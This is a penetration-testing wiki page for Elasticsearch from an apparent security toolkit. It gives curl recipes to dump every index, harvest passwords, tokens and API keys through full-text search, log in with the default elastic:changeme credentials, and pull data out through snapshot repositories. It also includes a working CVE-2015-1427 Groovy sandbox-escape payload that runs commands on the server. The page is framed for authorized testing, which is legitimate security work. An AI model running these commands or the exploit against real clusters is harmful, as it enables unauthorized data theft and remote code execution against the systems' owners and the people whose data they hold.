---
service: elasticsearch
title: Elasticsearch
ports: 9200, 9300
aliases: elastic, es
---

# Elasticsearch — quick wins

**When you see it:** 9200/tcp open and `curl -s http://H:9200/` returns a JSON banner with
`cluster_name` → confirms Elasticsearch, but **does not** by itself prove index or write
access. Confirm anonymous read authorization with `_cluster/state` or `_cat/indices?v`
(HTTP 200 and real JSON), and assess write permission separately. Security
(`xpack.security.enabled`) was off by default through ES 7.x, so an unprotected cluster is
still common; ES 8.0+ ships with TLS + auth enabled.

> Authorized testing only. Triage is read-only; steps marked ✏️ write to the target — get
> sign-off before creating or modifying indices.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-elastic.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-elastic.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `9200, 9300`.
- Environment gates grepped from the dispatcher source:
  - `ENUM_PASS`
  - `ENUM_USER`

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `curl`

### Phase catalog

- **1 / discovery** — HTTP/API endpoint discovery
- **2 / enumeration** — Cluster/config checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
curl -s http://H:9200/                          # banner: version, cluster name
curl -s http://H:9200/_cat/nodes?v              # node list, roles, versions
curl -s http://H:9200/_cat/indices?v            # all indices, doc counts, sizes
curl -s "http://H:9200/_xpack/security/user"    # auth disabled = 500 error; enabled = 401
curl -s http://H:9200/_cluster/health           # cluster status + shard count
```

## Quick wins

> **Branch off the dispatcher outcome first.** Accessible cluster/index metadata → pick a
> high-value index and read it; credential-prefix matches (`password`, `passwd`, `secret`,
> `token`, `api_key`) → inspect the matching saved documents; Kibana-only response → stop
> here and continue on 5601; authorization failure → retry HTTPS (the dispatcher uses
> `curl -k` on every port, including 9200/9300/5601/non-standard) or authenticated with
> **both** `ENUM_USER` and `ENUM_PASS` set. Setting `ENUM_USER` alone suppresses
> anonymous-access findings even without a password, so empty-password runs read as
> auth-gated by accident — set both or neither.

### Dump an entire index
```sh
# list indices first, then dump one:
curl -s "http://H:9200/<INDEX>/_search?pretty=true&size=9999"
```
*Why:* no auth required on unprotected nodes; `size=9999` overrides the default 10-doc
limit. Indices named `logstash-*`, `filebeat-*`, `.security`, `users`, `passwords` are
high value.

### Dump everything across all indices
```sh
curl -s "http://H:9200/_search?pretty=true&size=1000"
# paginate with scroll for large datasets:
curl -s "http://H:9200/_search?scroll=1m&size=500" -H 'Content-Type: application/json' \
  -d '{"query":{"match_all":{}}}'
```
*Why:* single request returns documents from every index the anonymous user can read.

### Search for credential keywords
```sh
curl -s "http://H:9200/_search?q=password&pretty=true&size=100"
curl -s "http://H:9200/_search?q=secret+OR+token+OR+api_key&pretty=true&size=100"
```
*Why:* Elasticsearch full-text search makes targeted keyword extraction trivial across
millions of log documents.

### Enumerate users (auth-enabled nodes)
```sh
curl -s http://H:9200/_security/user           # requires manage_security or superuser
curl -s http://H:9200/_security/role
# default password for old 'elastic' superuser:
curl -s http://elastic:changeme@H:9200/
```
*Why:* older ES clusters ship `elastic:changeme`; list reveals which accounts have
`superuser` role.

### CVE-2015-1427 — Groovy sandbox escape → RCE ✏️
*Affects ES < 1.4.3 and < 1.3.8 with dynamic scripting enabled.*
```sh
# confirm dynamic scripting is on (returns {"dynamic":true,...}):
curl -s "http://H:9200/_cluster/settings?pretty"

# PoC: execute 'id' via Groovy
curl -s "http://H:9200/_search" -H 'Content-Type: application/json' -d '{
  "size":1,
  "query":{"filtered":{"query":{"match_all":{}}}},
  "script_fields":{"rce":{"script":
    "java.lang.Math.class.forName(\"java.lang.Runtime\")
      .getMethod(\"exec\",String.class)
      .invoke(java.lang.Math.class.forName(\"java.lang.Runtime\")
        .getMethod(\"getRuntime\").invoke(null),\"id\")"
  }}
}'
```
*Why:* the Groovy sandbox can be escaped via `Math.class.forName()` to reach
`java.lang.Runtime.exec`; no auth required. Old ELK stacks on legacy SIEM/logging boxes
are still common.

> **Legacy-cluster RCE lead**: the dispatcher flags a repository/register-and-restore
> primitive from the CVE-2014-3120 era. Verify the exact Engine version and the scripting
> / repository prerequisites (`script.disable_dynamic: false`, writable snapshot repo) in
> `_cluster/settings` and `_cluster/stats` **before** any write action; X-Pack-era
> clusters block the write side of this.

### _snapshot exfiltration ✏️
```sh
# list configured snapshot repositories:
curl -s http://H:9200/_snapshot?pretty
# trigger a snapshot to a writable repo (e.g. fs type):
curl -s -X PUT "http://H:9200/_snapshot/<REPO>/<SNAP>?wait_for_completion=true"
# restore to your own node or read snapshot files if repo path is accessible
```
*Why:* if a filesystem or S3 snapshot repository is registered, you can snapshot all
indices and exfiltrate the data as files from the repo path.

## aranum helpers
- `enum-elastic.sh` — tries both HTTP and HTTPS on every supplied port (9200, 9300, 5601,
  non-standard) with `curl -k` so self-signed certs don't block collection; manual
  reproduction may need `-k` too. Pulls cluster health/state, `_cat/indices`,
  `_cluster/stats`, `_security/user` and `_xpack/security`, Kibana `/api/status`, and
  runs five credential-prefix searches (`password`, `passwd`, `secret`, `token`,
  `api_key`) — retaining only HTTP 200 responses. Only reports anonymous exposure after
  a privileged endpoint (`_cluster/state` or `_cat/indices`) returns 200; never writes
  to the cluster. Authenticated runs: export `ENUM_USER` and `ENUM_PASS` for Basic auth
  on every request (setting `ENUM_USER` alone suppresses anonymous findings even without
  a password). The dispatcher does **not** validate that the root response is Elasticsearch
  before probing — a catch-all HTTP route can produce misleading evidence; confirm
  `cluster_name` + `tagline` in the saved JSON before acting on a finding.

Elastic's probe needs curl installed; if it is missing the dispatcher logs a dependency-skipping line, and when curl IS present the first check against `_cluster/health` is a liveness assertion — the endpoint responds with a JSON body before any version hits are recorded.


## Gotchas
- ES 8.0+ enables TLS and auth by default; you'll get a `401` or TLS handshake failure
  — try `https://` and check for a misconfigured or self-signed cert.
- Port 9300 is the transport (node-to-node) port; pentesting tools target 9200 (REST API).
- `_cat/indices` returning only system indices (`.`) with a `yellow` status usually means
  auth IS enforced on data indices — test explicitly.
- Kibana (5601) often runs alongside; a Kibana UI without auth may expose dashboards with
  clickable data even when ES requires auth.
- CVE-2015-1427 requires `script.disable_dynamic: false` (the default pre-1.4.3) — check
  `_cluster/settings` before running the exploit.

## Sources
- HackTricks `9200-pentesting-elasticsearch` (ivanversluis/pentest-hacktricks mirror);
  CVE-2015-1427 (t0kx/exploit-CVE-2015-1427 on GitHub); Elastic REST API docs.

<!-- rev10:capabilities:start -->
<!-- synced from enum-elastic.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`
- `--timeout`

### External tools used

`curl`, `python3`

### CVEs / KB references

- [CVE-2014-3120](https://nvd.nist.gov/vuln/detail/CVE-2014-3120)

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-elastic.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `elasticsearch:8.11.3`

**Wire-protocol surface:** elasticsearch:8.11.3 single-node with security disabled; serves REST on 9200/tcp.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.89s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

